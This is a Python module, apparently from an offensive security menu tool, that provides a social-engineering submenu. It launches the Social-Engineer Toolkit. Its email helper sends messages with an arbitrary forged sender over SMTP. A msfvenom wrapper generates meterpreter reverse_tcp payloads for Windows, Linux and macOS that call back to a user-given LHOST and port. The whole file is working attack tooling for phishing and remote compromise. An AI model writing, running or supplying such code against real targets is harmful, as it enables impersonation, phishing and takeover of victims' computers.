import shutil
import questionary
from core.utils import console, run_cmd

def menu():
    action = questionary.select(
        "Social Engineering:",
        choices=[
            "Launch SET (Social-Engineer Toolkit)",
            "Email spoof helper (SMTP)",
            "Payload generator (msfvenom)",
            "Back",
        ],
    ).ask()

    if action == "Launch SET (Social-Engineer Toolkit)":
        launch_set()
    elif action == "Email spoof helper (SMTP)":
        email_spoof()
    elif action == "Payload generator (msfvenom)":
        msfvenom_helper()


def launch_set():
    if not shutil.which("setoolkit"):
        console.print(
            "[red]SET not installed.[/red]\n"
            "Install with:  [cyan]sudo apt install set[/cyan]"
        )
        return
    run_cmd(["setoolkit"])


def email_spoof():
    import smtplib
    from email.message import EmailMessage

    to       = questionary.text("To:").ask()
    frm      = questionary.text("From (display):", default="Admin <admin@example.com>").ask()
    subject  = questionary.text("Subject:").ask()
    body     = questionary.text("Body:").ask()
    smtp_host = questionary.text("SMTP host:", default="localhost").ask()
    smtp_port = int(questionary.text("SMTP port:", default="25").ask())

    if not (to and frm and subject):
        console.print("[red]Missing fields.[/red]")
        return

    msg = EmailMessage()
    msg["From"]    = frm
    msg["To"]      = to
    msg["Subject"] = subject
    msg.set_content(body)

    try:
        with smtplib.SMTP(smtp_host, smtp_port, timeout=10) as s:
            s.send_message(msg)
        console.print("[green]Sent.[/green]")
    except Exception as e:
        console.print(f"[red]Send failed: {e}[/red]")


def msfvenom_helper():
    if not shutil.which("msfvenom"):
        console.print(
            "[red]msfvenom not found.[/red]  (install Metasploit first)"
        )
        return

    lhost = questionary.text("LHOST:").ask()
    lport = questionary.text("LPORT:", default="4444").ask()
    payload = questionary.select(
        "Payload:",
        choices=[
            "windows/x64/meterpreter/reverse_tcp",
            "linux/x64/meterpreter/reverse_tcp",
            "osx/x64/meterpreter/reverse_tcp",
        ],
    ).ask()
    fmt = questionary.select(
        "Output format:",
        choices=["exe", "elf", "macho", "python", "c"],
    ).ask()
    out = questionary.text("Output filename:", default=f"payload.{fmt}").ask()

    run_cmd([
        "msfvenom", "-p", payload,
        f"LHOST={lhost}", f"LPORT={lport}",
        "-f", fmt, "-o", out,
    ])
